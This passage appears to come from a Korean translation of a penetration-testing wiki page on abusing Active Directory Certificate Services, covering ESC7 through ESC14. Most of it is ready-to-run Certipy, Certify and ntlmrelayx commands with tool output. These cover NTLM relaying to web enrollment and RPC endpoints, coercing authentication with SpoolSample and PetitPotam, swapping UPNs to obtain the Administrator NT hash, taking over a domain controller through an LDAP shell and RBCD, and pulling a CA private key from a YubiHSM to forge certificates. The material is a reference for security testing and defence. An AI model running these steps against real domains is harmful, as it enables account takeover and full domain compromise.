Certipy v4.0.0 - by Oliver Lyak (ly4k)

[*] Successfully issued certificate
```

마지막으로 `req` 명령과 `-retrieve <request ID>` 매개변수를 사용해 **발급된 인증서를 가져올** 수 있습니다.

```bash
certipy req -username john@corp.local -password Passw0rd -ca corp-DC-CA -target ca.corp.local -retrieve 785
Certipy v4.0.0 - by Oliver Lyak (ly4k)

[*] Rerieving certificate with ID 785
[*] Successfully retrieved certificate
[*] Got certificate with UPN 'administrator@corp.local'
[*] Certificate has no object SID
[*] Loaded private key from '785.key'
[*] Saved certificate and private key to 'administrator.pfx'
```

### <span class="translation-source-anchor" id="attack-3--manage-certificates-extension-abuse-setextension"></span>공격 3 – Manage Certificates 확장 기능 악용(SetExtension)

#### <span class="translation-source-anchor" id="explanation-8"></span>설명

기존 ESC7 악용 방식(EDITF 특성 활성화 또는 대기 중인 요청 승인) 외에도, **Certify 2.0**을 통해 엔터프라이즈 CA에서 *Manage Certificates* (일명 **인증서 관리자/담당자**) 역할만 있으면 사용할 수 있는 완전히 새로운 원시 기능이 공개되었습니다.<sup>[[3]](#references)</sup>

`ICertAdmin::SetExtension` RPC 메서드는 *Manage Certificates* 권한이 있는 모든 주체가 실행할 수 있습니다.  이 방법은 전통적으로 합법적인 CA가 **승인 대기 중인** 요청의 확장 필드를 업데이트하는 데 사용했지만, 공격자는 이를 악용해 승인 대기 중인 요청에 **기본값이 아닌 인증서 확장 필드를 추가**할 수 있습니다(예: `1.1.1.1`과 같은 사용자 지정 인증서 발급 정책 OID).

대상 템플릿에서 해당 확장의 **기본값을 정의하지 않으므로**, 요청이 최종 발급될 때 CA는 공격자가 제어하는 값을 덮어쓰지 않습니다. 따라서 결과 인증서에는 공격자가 선택한 확장이 포함되며, 이는 다음과 같은 효과를 낼 수 있습니다.

* 다른 취약한 템플릿의 애플리케이션/발급 정책 요구 사항을 충족합니다(권한 상승으로 이어짐).
* 예상치 못한 타사 시스템 신뢰를 부여하는 추가 EKU 또는 정책을 삽입합니다.

요컨대, 이전에는 ESC7에서 “덜 강력한” 쪽으로 여겨졌던 *Manage Certificates* 권한을 이제 CA 구성을 변경하거나 더 제한적인 *Manage CA* 권한을 요구하지 않고도 완전한 권한 상승이나 장기 지속성 확보에 활용할 수 있습니다.

#### <span class="translation-source-anchor" id="abusing-the-primitive-with-certify-20"></span>Certify 2.0으로 이 원시 기능 악용하기

1. ***대기 중* 상태로 남을 인증서 요청을 제출합니다.** 관리자의 승인이 필요한 템플릿을 사용하면 이를 강제할 수 있습니다.
   ```powershell
   Certify.exe request --ca SERVER\\CA-NAME --template SecureUser --subject "CN=User" --manager-approval
   # Take note of the returned Request ID
   ```

2. 새로운 `manage-ca` 명령을 사용해 **대기 중인 요청에 사용자 지정 확장을 추가**합니다.
   ```powershell
   Certify.exe manage-ca --ca SERVER\\CA-NAME \
                     --request-id 1337 \
                     --set-extension "1.1.1.1=DER,10,01 01 00 00"  # fake issuance-policy OID
   ```
   템플릿에 인증서 발급 정책 확장 필드가 이미 정의되어 있지 않으면, 발급 후에도 위 값이 유지됩니다.

3. **요청을 발급**하거나(*Manage Certificates* 승인 권한도 있는 경우), 운영자가 승인할 때까지 기다립니다. 발급되면 인증서를 다운로드합니다.
   ```powershell
   Certify.exe request-download --ca SERVER\\CA-NAME --id 1337
   ```

4. 이제 결과 인증서에는 악성 발급 정책 OID가 포함되어 있으며, 이후 공격(예: ESC13, 도메인 권한 상승 등)에 사용할 수 있습니다.

> 참고: Certipy ≥ 4.7에서도 `ca` 명령과 `-set-extension` 매개변수를 사용해 동일한 공격을 수행할 수 있습니다.

## <span class="translation-source-anchor" id="ntlm-relay-to-ad-cs-http-endpoints--esc8"></span>AD CS HTTP 엔드포인트에 대한 NTLM 릴레이 – ESC8

### <span class="translation-source-anchor" id="explanation-9"></span>설명

> [!TIP]
> 환경에 **AD CS가 설치되어** 있고, **취약한 웹 등록 엔드포인트**가 존재하며, **도메인 컴퓨터 등록 및 클라이언트 인증**을 허용하는 **인증서 템플릿이 하나 이상 게시되어** 있는 경우(기본 **`Machine`** 템플릿 등), 스풀러 서비스가 활성화된 **모든 컴퓨터가 공격자에게 침해될 수 있습니다**!

AD CS는 관리자가 설치할 수 있는 추가 서버 역할을 통해 제공되는 여러 **HTTP 기반 등록 방법**을 지원합니다. HTTP 기반 인증서 등록을 위한 이러한 인터페이스는 **NTLM 릴레이 공격**에 취약합니다. 공격자는 **침해된 컴퓨터에서 인바운드 NTLM을 통해 인증하는 모든 AD 계정을 가장할 수 있습니다**. 피해자 계정을 가장한 공격자는 이러한 웹 인터페이스에 액세스하여 **`User` 또는 `Machine` 인증서 템플릿을 사용해 클라이언트 인증 인증서를 요청할 수 있습니다**.

- **웹 등록 인터페이스** (`http://<caserver>/certsrv/`에서 사용할 수 있는 오래된 ASP 애플리케이션)는 기본적으로 HTTP만 사용하므로 NTLM 릴레이 공격으로부터 보호하지 못합니다. 또한 이 인터페이스는 Authorization HTTP 헤더를 통한 NTLM 인증만 명시적으로 허용하므로 Kerberos와 같은 더 안전한 인증 방법은 사용할 수 없습니다.
- **인증서 등록 서비스** (CES), **인증서 등록 정책** (CEP) 웹 서비스 및 **네트워크 장치 등록 서비스** (NDES)는 기본적으로 Authorization HTTP 헤더를 통한 협상 인증을 지원합니다. 협상 인증은 Kerberos와 **NTLM**을 모두 **지원하므로** , 공격자는 릴레이 공격 중 인증을 **NTLM으로 다운그레이드할** 수 있습니다. 이러한 웹 서비스는 기본적으로 HTTPS를 사용하지만, HTTPS만으로는 **NTLM 릴레이 공격을 막을 수 없습니다**. HTTPS 서비스에 대한 NTLM 릴레이 공격은 HTTPS를 채널 바인딩과 함께 사용하는 경우에만 방지할 수 있습니다. 안타깝게도 AD CS는 채널 바인딩에 필요한 IIS용 인증 확장 보호(Extended Protection for Authentication)를 활성화하지 않습니다.<sup>[[6]](#references)</sup>

NTLM 릴레이 공격의 일반적인 **문제**는 **NTLM 세션의 지속 시간이 짧고** , 공격자가 **NTLM 서명을 요구하는** 서비스와 상호 작용할 수 없다는 점입니다.

하지만 NTLM 릴레이 공격을 악용해 사용자의 인증서를 획득하면 이러한 제약을 극복할 수 있습니다. 세션의 지속 시간은 인증서의 유효 기간에 따라 결정되며, 해당 인증서는 **NTLM 서명을 의무화하는** 서비스에서도 사용할 수 있습니다. 도난당한 인증서를 사용하는 방법은 다음을 참조하세요:


{{#ref}}
account-persistence.md
{{#endref}}

NTLM 릴레이 공격의 또 다른 제약은 **피해자 계정이 공격자가 제어하는 컴퓨터에 인증해야 한다**는 점입니다. 공격자는 기다리거나 다음과 같이 인증을 **강제로 유도**할 수 있습니다:


{{#ref}}
../printers-spooler-service-abuse.md
{{#endref}}

### <span class="translation-source-anchor" id="abuse-6"></span>**악용**

[**Certify**](https://github.com/GhostPack/Certify)의 `cas`는 **활성화된 HTTP AD CS 엔드포인트**를 열거합니다:<sup>[[4]](#references)</sup>

```
Certify.exe cas
```

<figure><img src="../../../images/image (72).png" alt=""><figcaption></figcaption></figure>

`msPKI-Enrollment-Servers` 속성은 엔터프라이즈 인증 기관(CA)이 인증서 등록 서비스(CES) 엔드포인트를 저장하는 데 사용됩니다. 이러한 엔드포인트는 **Certutil.exe** 도구를 사용해 구문 분석하고 나열할 수 있습니다:

```
certutil.exe -enrollmentServerURL -config DC01.DOMAIN.LOCAL\DOMAIN-CA
```

<figure><img src="../../../images/image (757).png" alt=""><figcaption></figcaption></figure>

```bash
Import-Module PSPKI
Get-CertificationAuthority | select Name,Enroll* | Format-List *
```

<figure><img src="../../../images/image (940).png" alt=""><figcaption></figcaption></figure>

#### <span class="translation-source-anchor" id="abuse-with-certify"></span>Certify를 사용한 악용

```bash
## In the victim machine
# Prepare to send traffic to the compromised machine 445 port to 445 in the attackers machine
PortBender redirect 445 8445
rportfwd 8445 127.0.0.1 445
# Prepare a proxy that the attacker can use
socks 1080

## In the attackers
proxychains ntlmrelayx.py -t http://<AC Server IP>/certsrv/certfnsh.asp -smb2support --adcs --no-http-server

# Force authentication from victim to compromised machine with port forwards
execute-assembly C:\SpoolSample\SpoolSample\bin\Debug\SpoolSample.exe <victim> <compromised>
```

#### <span class="translation-source-anchor" id="abuse-with-certipy"></span>[Certipy](https://github.com/ly4k/Certipy)를 사용한 악용

기본적으로 Certipy는 릴레이되는 계정 이름이 `$`로 끝나는지 여부에 따라 `Machine` 또는 `User` 템플릿을 기준으로 인증서를 요청합니다. 다른 템플릿을 지정하려면 `-template` 매개 변수를 사용하면 됩니다.

그런 다음 [PetitPotam](https://github.com/ly4k/PetitPotam)과 같은 기법을 사용해 인증을 강제로 유도할 수 있습니다. 도메인 컨트롤러를 대상으로 할 때는 `-template DomainController`를 지정해야 합니다.

```bash
certipy relay -ca ca.corp.local
Certipy v4.0.0 - by Oliver Lyak (ly4k)

[*] Targeting http://ca.corp.local/certsrv/certfnsh.asp
[*] Listening on 0.0.0.0:445
[*] Requesting certificate for 'CORP\\Administrator' based on the template 'User'
[*] Got certificate with UPN 'Administrator@corp.local'
[*] Certificate object SID is 'S-1-5-21-980154951-4172460254-2779440654-500'
[*] Saved certificate and private key to 'administrator.pfx'
[*] Exiting...
```

## <span class="translation-source-anchor" id="no-security-extension---esc9"></span>보안 확장 없음 - ESC9 <a href="#id-5485" id="id-5485"></a>

### <span class="translation-source-anchor" id="explanation-10"></span>설명

**`CT_FLAG_NO_SECURITY_EXTENSION`** (`0x80000`) 값인 **`msPKI-Enrollment-Flag`** 은 ESC9라고도 불리며, 인증서에서 `szOID_NTDS_CA_SECURITY_EXT` SID 확장을 생략합니다. 이전 ESC9 예시는 KDC 호환 동작(`StrongCertificateBindingEnforcement=1`) 또는 별도의 취약한 Schannel 매핑 경로에 의존합니다. 값 `1`은 **과거 호환성 설정**이지 현재 기본값이 아닙니다. Microsoft에 따르면 2025년 9월 9일 Windows 보안 업데이트부터 KDC 재정의 설정은 지원되지 않습니다. 이전 방식을 적용하기 전에 대상의 실제 업데이트 상태와 인증 엔드포인트를 확인하세요.<sup>[[7]](#references)</sup> 참조: [Microsoft의 배포 지침](https://support.microsoft.com/en-us/servicing/os/windows-server/2022/05/kb5014754-certificate-based-authentication-changes-on-windows-domain-controllers).

이 플래그 설정의 중요성이 커지는 조건은 다음과 같습니다:

- 구형 호환 KDC에서는 적용되는 인증서 바인딩 정책이 해당 매핑을 허용하거나, Schannel 엔드포인트에서 `CertificateMappingMethods` 비트 `0x4`를 통해 UPN 매핑을 별도로 활성화합니다.
- 인증서의 `msPKI-Enrollment-Flag` 설정에서 `CT_FLAG_NO_SECURITY_EXTENSION` 플래그가 지정되어 있습니다.
- 인증서에 클라이언트 인증 EKU가 지정되어 있습니다.
- 다른 계정을 탈취할 대상으로 삼을 계정에 대해 `GenericWrite` 권한을 보유하고 있습니다.

### <span class="translation-source-anchor" id="abuse-scenario"></span>악용 시나리오

`John@corp.local`이 `Jane@corp.local`에 대한 `GenericWrite` 권한을 보유하고 있으며, `Administrator@corp.local`을 탈취하려 한다고 가정해 보겠습니다. `Jane@corp.local`이 등록할 수 있는 `ESC9` 인증서 템플릿은 `msPKI-Enrollment-Flag` 설정에서 `CT_FLAG_NO_SECURITY_EXTENSION` 플래그가 지정되도록 구성되어 있습니다.

먼저 `Jane`의 `GenericWrite` 권한을 이용해 Shadow Credentials로 `John`의 해시를 획득합니다:

```bash
certipy shadow auto -username John@corp.local -password Passw0rd! -account Jane
```

그런 다음 `Jane`의 `userPrincipalName`을 도메인 부분 `@corp.local`을 의도적으로 생략한 `Administrator`로 변경합니다:

```bash
certipy account update -username John@corp.local -password Passw0rd! -user Jane -upn Administrator
```

`Administrator@corp.local`의 `Administrator`은 여전히 `userPrincipalName`의 것과 구별되므로, 이 변경은 제약 조건을 위반하지 않습니다.

그다음 취약한 것으로 표시된 `ESC9` 인증서 템플릿을 `Jane`으로 요청합니다:

```bash
certipy req -username jane@corp.local -hashes <hash> -ca corp-DC-CA -template ESC9
```

인증서의 `userPrincipalName`에는 “object SID” 없이 `Administrator`가 반영됩니다.

이어서 `Jane`의 `userPrincipalName`을 원래 값인 `Jane@corp.local`로 되돌립니다:

```bash
certipy account update -username John@corp.local -password Passw0rd! -user Jane -upn Jane@corp.local
```

이제 발급된 인증서로 인증을 시도하면 `Administrator@corp.local`의 NT 해시가 반환됩니다. 인증서에 도메인 지정이 없으므로 명령에 `-domain <domain>`을 포함해야 합니다:

```bash
certipy auth -pfx administrator.pfx -domain corp.local
```

## <span class="translation-source-anchor" id="weak-certificate-mappings---esc10"></span>취약한 인증서 매핑 - ESC10

### <span class="translation-source-anchor" id="explanation-11"></span>설명

ESC10에서는 서로 다른 두 가지 인증서 매핑 정책이 자주 함께 언급됩니다. 해당 인증을 실제로 처리하는 엔드포인트의 설정을 확인하세요:

- Schannel의 `CertificateMappingMethods`는 `HKEY_LOCAL_MACHINE\System\CurrentControlSet\Control\SecurityProviders\Schannel` 아래에서 애플리케이션 서버의 TLS 클라이언트 인증서 매핑을 제어합니다. UPN 비트는 `0x4`이며, 업데이트된 시스템의 기본값은 `0x18`(`0x8 | 0x10`)입니다.
- KDC의 `StrongCertificateBindingEnforcement`는 `HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Services\Kdc`에서 과거 Kerberos 인증서 바인딩 호환성을 제어했습니다. 값 `1`은 현재 기본값으로 신뢰할 수 없으며, Microsoft는 2025년 9월 9일 Windows 보안 업데이트를 통해 이 재정의 설정에 대한 지원을 종료했습니다. 이 설정 상태만으로는 Schannel의 UPN 매핑을 알 수 없습니다.<sup>[[7]](#references)</sup>

**사례 1**

과거에는 이전 버전의 KDC가 `StrongCertificateBindingEnforcement=0` 설정을 따르는 경우가 있었습니다. 현재 패치가 적용된 시스템에서는 이 재정의 설정이 더 이상 지원되지 않으므로 업데이트 수준을 확인하세요.

**사례 2**

Schannel 클라이언트 인증서 엔드포인트에서 `CertificateMappingMethods`의 UPN 비트(`0x4`)가 활성화된 경우입니다. 이는 KDC 강한 바인딩 적용과는 별개의 설정이며, 여전히 발급 가능한 클라이언트 인증 인증서와 매핑된 계정 속성에 대한 실질적인 제어 권한이 필요합니다.

### <span class="translation-source-anchor" id="abuse-case-1"></span>악용 사례 1

KDC가 여전히 `StrongCertificateBindingEnforcement=0` 설정을 따르는 이전 배포 환경에서는 계정의 `userPrincipalName`을 제어하는 것이 다른 계정으로 이어지는 취약한 매핑 경로의 일부가 될 수 있습니다. 필요한 인증서 발급, 매핑, 대상 ID 및 인증 성공 여부를 각각 확인해야 합니다. `GenericWrite` ACE나 레지스트리 값만으로는 계정 탈취가 성립하지 않습니다.

예를 들어 공격자가 `Jane@corp.local`에 대한 `GenericWrite` 권한을 보유하고 있고 `Administrator@corp.local`을 침해하려 한다고 가정해 보겠습니다. 이 절차는 ESC9와 유사하며, 모든 인증서 템플릿을 사용할 수 있습니다.

먼저 `Jane`의 해시를 가져옵니다. 이때 `GenericWrite` 권한을 악용해 Shadow Credentials를 사용합니다.

```bash
certipy shadow autho -username John@corp.local -p Passw0rd! -a Jane
```

그런 다음 제약 조건 위반을 피하기 위해 `@corp.local` 부분은 의도적으로 생략하고 `Jane`의 `userPrincipalName`을 `Administrator`로 변경합니다.

```bash
certipy account update -username John@corp.local -password Passw0rd! -user Jane -upn Administrator
```

그다음 기본 `User` 템플릿을 사용해 `Jane`으로 클라이언트 인증용 인증서를 요청합니다.

```bash
certipy req -ca 'corp-DC-CA' -username Jane@corp.local -hashes <hash>
```

이후 `Jane`의 `userPrincipalName`을 원래 값인 `Jane@corp.local`로 되돌립니다.

```bash
certipy account update -username John@corp.local -password Passw0rd! -user Jane -upn Jane@corp.local
```

획득한 인증서로 인증하면 `Administrator@corp.local`의 NT 해시를 얻을 수 있습니다. 인증서에 도메인 정보가 없으므로 명령에서 도메인을 지정해야 합니다.

```bash
certipy auth -pfx administrator.pfx -domain corp.local
```

### <span class="translation-source-anchor" id="abuse-case-2"></span>악용 사례 2

`CertificateMappingMethods`에 `UPN` 비트 플래그(`0x4`)가 포함된 경우, `GenericWrite` 권한이 있는 계정 A는 `userPrincipalName` 속성이 없는 모든 계정 B를 침해할 수 있습니다. 여기에는 컴퓨터 계정과 기본 제공 도메인 관리자 계정인 `Administrator`도 포함됩니다.

여기서는 `DC$@corp.local`을 침해하는 것이 목표입니다. 먼저 `GenericWrite` 권한을 활용해 Shadow Credentials로 `Jane`의 해시를 가져옵니다.

```bash
certipy shadow auto -username John@corp.local -p Passw0rd! -account Jane
```

그런 다음 `Jane`의 `userPrincipalName`을 `DC$@corp.local`로 설정합니다.

```bash
certipy account update -username John@corp.local -password Passw0rd! -user Jane -upn 'DC$@corp.local'
```

기본 `User` 템플릿을 사용해 `Jane`으로 클라이언트 인증용 인증서를 요청합니다.

```bash
certipy req -ca 'corp-DC-CA' -username Jane@corp.local -hashes <hash>
```

이 절차가 끝나면 `Jane`의 `userPrincipalName`을 원래 값으로 되돌립니다.

```bash
certipy account update -username John@corp.local -password Passw0rd! -user Jane -upn 'Jane@corp.local'
```

Schannel을 통해 인증하려면 Certipy의 `-ldap-shell` 옵션을 사용합니다. 인증에 성공하면 `u:CORP\DC$`로 표시됩니다.

```bash
certipy auth -pfx dc.pfx -dc-ip 172.16.126.128 -ldap-shell
```

LDAP 셸에서 `set_rbcd` 같은 명령을 사용하면 리소스 기반 제한 위임(RBCD) 공격을 수행해 도메인 컨트롤러를 침해할 수 있습니다.

```bash
certipy auth -pfx dc.pfx -dc-ip 172.16.126.128 -ldap-shell
```

이 취약점은 `userPrincipalName`이 없거나 `sAMAccountName`과 일치하지 않는 모든 사용자 계정에도 적용됩니다. 기본적으로 `userPrincipalName`이 없고 LDAP 권한이 높아 주요 표적이 되는 계정은 기본 `Administrator@corp.local`입니다.

## <span class="translation-source-anchor" id="relaying-ntlm-to-icpr---esc11"></span>NTLM을 ICPR로 릴레이하기 - ESC11

### <span class="translation-source-anchor" id="explanation-12"></span>설명

CA 서버가 `IF_ENFORCEENCRYPTICERTREQUEST`로 구성되어 있지 않으면 RPC 서비스를 통해 서명 없이 NTLM 릴레이 공격을 수행할 수 있습니다. [여기에서 참조](https://blog.compass-security.com/2022/11/relaying-to-ad-certificate-services-over-rpc/).<sup>[[10]](#references)</sup>

`certipy`를 사용하면 `Enforce Encryption for Requests`이 비활성화되어 있는지 열거할 수 있으며, certipy는 `ESC11` 취약점을 표시합니다.

```bash
$ certipy find -u <user>@domain.local -p 'password' -dc-ip 192.168.100.100 -stdout
Certipy v4.0.0 - by Oliver Lyak (ly4k)

Certificate Authorities
  0
    CA Name                             : DC01-CA
    DNS Name                            : DC01.domain.local
    Certificate Subject                 : CN=DC01-CA, DC=domain, DC=local
    ....
    Enforce Encryption for Requests     : Disabled
    ....
    [!] Vulnerabilities
      ESC11                             : Encryption is not enforced for ICPR requests and Request Disposition is set to Issue

```

### <span class="translation-source-anchor" id="abuse-scenario-1"></span>악용 시나리오

릴레이 서버를 설정해야 합니다:

```bash
$ certipy relay -target 'rpc://DC01.domain.local' -ca 'DC01-CA' -dc-ip 192.168.100.100
Certipy v4.7.0 - by Oliver Lyak (ly4k)

[*] Targeting rpc://DC01.domain.local (ESC11)
[*] Listening on 0.0.0.0:445
[*] Connecting to ncacn_ip_tcp:DC01.domain.local[135] to determine ICPR stringbinding
[*] Attacking user 'Administrator@DOMAIN'
[*] Template was not defined. Defaulting to Machine/User
[*] Requesting certificate for user 'Administrator' with template 'User'
[*] Requesting certificate via RPC
[*] Successfully requested certificate
[*] Request ID is 10
[*] Got certificate with UPN 'Administrator@domain.local'
[*] Certificate object SID is 'S-1-5-21-1597581903-3066826612-568686062-500'
[*] Saved certificate and private key to 'administrator.pfx'
[*] Exiting...
```

참고: 도메인 컨트롤러의 경우 DomainController에서 `-template`을 지정해야 합니다.

또는 [sploutchy의 impacket 포크](https://github.com/sploutchy/impacket)를 사용할 수 있습니다:

```bash
$ ntlmrelayx.py -t rpc://192.168.100.100 -rpc-mode ICPR -icpr-ca-name DC01-CA -smb2support
```

## <span class="translation-source-anchor" id="shell-access-to-adcs-ca-with-yubihsm---esc12"></span>YubiHSM을 사용한 ADCS CA 셸 접근 - ESC12

### <span class="translation-source-anchor" id="explanation-13"></span>설명

관리자는 인증 기관이 "Yubico YubiHSM2"와 같은 외부 장치에 키를 저장하도록 설정할 수 있습니다.

USB 장치를 USB 포트를 통해 CA 서버에 연결하거나, CA 서버가 가상 머신인 경우 USB 장치 서버를 통해 연결하면, YubiHSM에서 키를 생성하고 사용하기 위해 키 저장소 공급자에 인증 키(때로는 "암호"라고도 함)가 필요합니다.

이 키/암호는 `HKEY_LOCAL_MACHINE\SOFTWARE\Yubico\YubiHSM\AuthKeysetPassword` 아래 레지스트리에 일반 텍스트로 저장됩니다.

참조: [여기](https://pkiblog.knobloch.info/esc12-shell-access-to-adcs-ca-with-yubihsm).<sup>[[11]](#references)</sup>

### <span class="translation-source-anchor" id="abuse-scenario-2"></span>악용 시나리오

셸 접근 권한을 얻었을 때 CA의 개인 키가 물리적 USB 장치에 저장되어 있다면 해당 키를 복구할 수 있습니다.

먼저 CA 인증서(공개 인증서)를 가져온 다음 다음을 수행해야 합니다:

```cmd
# import it to the user store with CA certificate
$ certutil -addstore -user my <CA certificate file>

# Associated with the private key in the YubiHSM2 device
$ certutil -csp "YubiHSM Key Storage Provider" -repairstore -user my <CA Common Name>
```

마지막으로 certutil `-sign` 명령을 사용하여 CA 인증서와 개인 키로 임의의 새 인증서를 위조합니다.

## <span class="translation-source-anchor" id="oid-group-link-abuse---esc13"></span>OID 그룹 연결 악용 - ESC13

### <span class="translation-source-anchor" id="explanation-14"></span>설명

`msPKI-Certificate-Policy` 특성을 사용하면 발급 정책을 인증서 템플릿에 추가할 수 있습니다. 발급 정책을 담당하는 `msPKI-Enterprise-Oid` 개체는 PKI OID 컨테이너의 구성 명명 컨텍스트(CN=OID,CN=Public Key Services,CN=Services)에서 찾을 수 있습니다. 이 개체의 `msDS-OIDToGroupLink` 특성을 사용하여 정책을 AD 그룹에 연결할 수 있습니다. 그러면 시스템은 인증서를 제시하는 사용자가 해당 그룹의 구성원인 것처럼 인증을 허용합니다. [여기에서 참조](https://posts.specterops.io/adcs-esc13-abuse-technique-fda4272fbd53).<sup>[[12]](#references)</sup>

즉, 사용자가 인증서를 등록할 권한이 있고 해당 인증서가 OID 그룹에 연결되어 있으면 사용자는 이 그룹의 권한을 상속할 수 있습니다.

[Check-ADCSESC13.ps1](https://github.com/JonasBK/Powershell/blob/master/Check-ADCSESC13.ps1)을 사용하여 OIDToGroupLink를 찾습니다:

```bash
Enumerating OIDs
------------------------
OID 23541150.FCB720D24BC82FBD1A33CB406A14094D links to group: CN=VulnerableGroup,CN=Users,DC=domain,DC=local

OID DisplayName: 1.3.6.1.4.1.311.21.8.3025710.4393146.2181807.13924342.9568199.8.4253412.23541150
OID DistinguishedName: CN=23541150.FCB720D24BC82FBD1A33CB406A14094D,CN=OID,CN=Public Key Services,CN=Services,CN=Configuration,DC=domain,DC=local
OID msPKI-Cert-Template-OID: 1.3.6.1.4.1.311.21.8.3025710.4393146.2181807.13924342.9568199.8.4253412.23541150
OID msDS-OIDToGroupLink: CN=VulnerableGroup,CN=Users,DC=domain,DC=local
------------------------
Enumerating certificate templates
------------------------
Certificate template VulnerableTemplate may be used to obtain membership of CN=VulnerableGroup,CN=Users,DC=domain,DC=local

Certificate template Name: VulnerableTemplate
OID DisplayName: 1.3.6.1.4.1.311.21.8.3025710.4393146.2181807.13924342.9568199.8.4253412.23541150
OID DistinguishedName: CN=23541150.FCB720D24BC82FBD1A33CB406A14094D,CN=OID,CN=Public Key Services,CN=Services,CN=Configuration,DC=domain,DC=local
OID msPKI-Cert-Template-OID: 1.3.6.1.4.1.311.21.8.3025710.4393146.2181807.13924342.9568199.8.4253412.23541150
OID msDS-OIDToGroupLink: CN=VulnerableGroup,CN=Users,DC=domain,DC=local
------------------------
```

### <span class="translation-source-anchor" id="abuse-scenario-3"></span>악용 시나리오

사용자 권한을 찾으려면 `certipy find` 또는 `Certify.exe find /showAllPermissions`을 사용할 수 있습니다.

`John`에게 `VulnerableTemplate` 등록 권한이 있으면 사용자는 `VulnerableGroup` 그룹의 권한을 상속할 수 있습니다.

템플릿만 지정하면 OIDToGroupLink 권한이 있는 인증서를 받을 수 있습니다.

```bash
certipy req -u "John@domain.local" -p "password" -dc-ip 192.168.100.100 -target "DC01.domain.local" -ca 'DC01-CA' -template 'VulnerableTemplate'
```

## <span class="translation-source-anchor" id="explicit-certificate-mapping-abuse--esc14"></span>명시적 인증서 매핑 악용 — ESC14

### <span class="translation-source-anchor" id="explanation-15"></span>설명

https://github.com/ly4k/Certipy/wiki/06-%E2%80%90-Privilege-Escalation#esc14-weak-explicit-certificate-mapping의 설명은 매우 상세합니다. 아래는 원문을 인용한 내용입니다.<sup>[[14]](#references)</sup>

ESC14는 주로 Active Directory 사용자 또는 컴퓨터 계정의 `altSecurityIdentities` 특성을 오용하거나 안전하지 않게 구성하여 발생하는 "취약한 명시적 인증서 매핑"의 취약점을 다룹니다. 이 다중값 특성을 사용하면 관리자가 인증 목적으로 X.509 인증서를 AD 계정에 수동으로 연결할 수 있습니다. 이러한 명시적 매핑이 설정되면 기본 인증서 매핑 로직을 재정의할 수 있습니다. 기본 로직은 일반적으로 인증서의 SAN에 포함된 UPN 또는 DNS 이름이나 `szOID_NTDS_CA_SECURITY_EXT` 보안 확장에 포함된 SID를 사용합니다.

인증서를 식별하는 데 `altSecurityIdentities` 특성에 사용된 문자열 값의 범위가 지나치게 넓거나, 쉽게 추측할 수 있거나, 고유하지 않은 인증서 필드에 의존하거나, 쉽게 스푸핑할 수 있는 인증서 구성 요소를 사용하는 경우 "취약한" 매핑이 발생합니다. 공격자가 권한 있는 계정에 대해 이처럼 취약하게 정의된 명시적 매핑과 특성이 일치하는 인증서를 얻거나 만들어낼 수 있다면, 해당 인증서를 사용해 그 계정으로 인증하고 계정을 사칭할 수 있습니다.

잠재적으로 취약한 `altSecurityIdentities` 매핑 문자열의 예는 다음과 같습니다:

- 일반적인 주체 공통 이름(CN)만을 기준으로 매핑: 예: `X509:<S>CN=SomeUser`. 공격자는 보안이 덜한 출처에서 이 CN이 포함된 인증서를 얻을 수 있습니다.
- 특정 일련 번호나 주체 키 식별자와 같은 추가 조건 없이 지나치게 일반적인 발급자 고유 이름(DN) 또는 주체 DN을 사용하는 경우: 예: `X509:<I>CN=SomeInternalCA<S>CN=GenericUser`.
- 공격자가 합법적으로 얻거나 위조할 수 있는 인증서에서 충족할 수 있는 다른 예측 가능한 패턴이나 암호화되지 않은 식별자를 사용합니다(CA를 침해했거나 ESC1과 같은 취약한 템플릿을 발견한 경우).

`altSecurityIdentities` 특성은 다음과 같은 여러 매핑 형식을 지원합니다:

- `X509:<I>IssuerDN<S>SubjectDN` (발급자 DN 및 주체 DN 전체를 기준으로 매핑)
- `X509:<SKI>SubjectKeyIdentifier` (인증서의 주체 키 식별자 확장 값을 기준으로 매핑)
- `X509:<SR>SerialNumberBackedByIssuerDN` (일련 번호를 기준으로 매핑하며, 발급자 DN을 암묵적으로 한정자로 사용) - 이는 표준 형식이 아니며, 일반적으로 `<I>IssuerDN<SR>SerialNumber`를 사용합니다.
- `X509:<RFC822>EmailAddress` (SAN에 포함된 RFC822 이름, 일반적으로 이메일 주소를 기준으로 매핑)
- `X509:<SHA1-PUKEY>Thumbprint-of-Raw-PublicKey` (인증서의 원시 공개 키에 대한 SHA1 해시를 기준으로 매핑 - 일반적으로 강력함)

이러한 매핑의 보안은 매핑에 사용된 식별자에 따라 달라집니다. Microsoft는 이메일 또는 주체 이름을 기반으로 하는 매핑(`X509:<RFC822>` 포함)을 **취약한** 매핑으로 분류합니다. 전체 적용 모드에서는 강력한 매핑이 없는 인증서가 거부됩니다. 2025년 9월 Windows 보안 업데이트로 호환성 모드로 되돌리는 옵션이 제거되었습니다. 따라서 취약한 매핑만으로는 현재 신뢰할 수 있는 가장 경로가 되지 않습니다. 취약한 매핑 시나리오를 평가하기 전에 도메인 컨트롤러의 실제 패치 수준과 인증서 매핑 동작을 확인하세요. `altSecurityIdentities`에 대한 쓰기 권한은 별도의 조사 단서입니다. 적절한 신뢰 인증서를 보유한 공격자는 유효 권한 및 인증서 유효성 검사에 따라 **강력한** 명시적 매핑을 추가할 수 있습니다. [Microsoft KB5014754](https://support.microsoft.com/en-us/servicing/os/windows-server/2022/05/kb5014754-certificate-based-authentication-changes-on-windows-domain-controllers) 및 [ESC14 연구](https://specterops.io/blog/2024/02/28/adcs-esc14-abuse-technique/)를 참조하세요.

인증서 인증 실패의 원인도 진단해야 합니다. 인증서 자체가 여전히 유효하더라도 대상 계정이 비활성화되어 있거나 암호가 만료되면 로그인이 차단될 수 있습니다.

### <span class="translation-source-anchor" id="abuse-scenario-4"></span>악용 시나리오

ESC14는 Active Directory(AD)의 **명시적 인증서 매핑** , 특히 `altSecurityIdentities` 특성을 대상으로 합니다. 이 특성이 설정되어 있다면(의도된 설정이든 잘못된 구성으로 인한 것이든) 공격자는 매핑과 일치하는 인증서를 제시해 계정을 가장할 수 있습니다.

#### <span class="translation-source-anchor" id="scenario-a-attacker-can-write-to-altsecurityidentities"></span>시나리오 A: 공격자가 `altSecurityIdentities`에 쓸 수 있음

 **전제 조건**: 공격자에게 대상 계정의 `altSecurityIdentities` 특성에 대한 쓰기 권한이 있거나, 대상 AD 개체에 다음 권한 중 하나를 부여할 권한이 있습니다.  
- 속성 쓰기 `altSecurityIdentities`  
- 속성 쓰기 `Public-Information`  
- 속성 쓰기(모두)  
- `WriteDACL`  
- `WriteOwner`*  
- `GenericWrite`  
- `GenericAll`  
- 소유자*.
